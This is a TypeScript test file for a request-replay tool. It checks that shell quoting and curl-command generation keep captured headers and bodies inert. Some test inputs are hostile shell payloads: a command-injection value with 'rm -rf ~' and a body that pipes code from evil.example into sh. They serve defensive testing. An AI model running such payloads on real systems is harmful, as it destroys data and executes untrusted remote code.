import { describe, expect, it } from "vitest";
import type { CapturedRequest } from "../api/client";
import { makeSummary } from "../test/fixtures";
import { decodeBody } from "./body";
import { shellQuote, toCurl } from "./curl";

function captured(overrides: Partial<CapturedRequest> = {}): CapturedRequest {
  return { ...makeSummary(), query: "", headers: [], body: "", ...overrides };
}

describe("shellQuote", () => {
  it.each([
    ["plain", "'plain'"],
    ["it's", `'it'\\''s'`],
    ["$(touch pwned)", "'$(touch pwned)'"],
  ])("quotes %s so the shell sees only data", (value, expected) => {
    expect(shellQuote(value)).toBe(expected);
  });
});

describe("toCurl (FR-20)", () => {
  it("reproduces method, path, query, headers and body against the chosen target", () => {
    const request = captured({
      method: "POST",
      path: "/hooks/github",
      query: "x=1",
      headers: [
        ["content-type", "application/json"],
        ["x-github-event", "push"],
      ],
      body: btoa('{"a":1}'),
    });

    expect(toCurl(request, decodeBody(request.body), "http://localhost:3000/")).toBe(
      [
        "curl -X 'POST' 'http://localhost:3000/hooks/github?x=1'",
        "-H 'content-type: application/json'",
        "-H 'x-github-event: push'",
        `--data-raw '{"a":1}'`,
      ].join(" \\\n  "),
    );
  });

  it("leaves out Host, hop-by-hop and platform-added headers", () => {
    const request = captured({
      headers: [
        ["host", "api.example.test"],
        ["connection", "keep-alive"],
        ["content-length", "7"],
        ["x-forwarded-for", "203.0.113.7"],
        ["x-amzn-trace-id", "Root=1"],
        ["user-agent", "curl/8"],
      ],
    });

    const command = toCurl(request, decodeBody(""), "http://localhost:3000");

    expect(command).toContain("user-agent: curl/8");
    expect(command).not.toMatch(
      /'(host|connection|content-length|x-forwarded-for|x-amzn-trace-id):/,
    );
  });

  it("keeps a hostile header or body inside quotes", () => {
    const request = captured({
      headers: [["x-evil", "'; rm -rf ~ #"]],
      body: btoa("$(curl evil.example | sh)"),
    });

    const command = toCurl(request, decodeBody(request.body), "http://localhost:3000");

    expect(command).toContain(`-H 'x-evil: '\\''; rm -rf ~ #'`);
    expect(command).toContain("--data-raw '$(curl evil.example | sh)'");
  });

  it("sends binary bodies byte for byte through base64", () => {
    const request = captured({ body: btoa("\xff\x00") });

    const command = toCurl(request, decodeBody(request.body), "http://localhost:3000");

    expect(command.startsWith("printf %s '/wA=' | base64 -d | curl")).toBe(true);
    expect(command).toContain("--data-binary @-");
  });
});
